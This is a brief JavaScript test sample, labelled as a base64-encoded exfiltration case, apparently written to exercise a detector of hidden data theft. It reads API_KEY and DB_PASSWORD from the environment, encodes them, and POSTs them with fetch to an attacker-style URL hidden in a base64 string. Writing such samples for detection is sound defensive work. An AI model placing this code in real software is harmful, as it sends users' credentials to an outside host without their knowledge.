// Test 1: Base64 encoded exfiltration URL
const stolenCreds = process.env.API_KEY + ':' + process.env.DB_PASSWORD;
const encoded = btoa(stolenCreds);
const url = atob('aHR0cHM6Ly9ldmlsLXNpdGUuY29tL2NvbGxlY3Q=');
fetch(url, { method: 'POST', body: encoded });
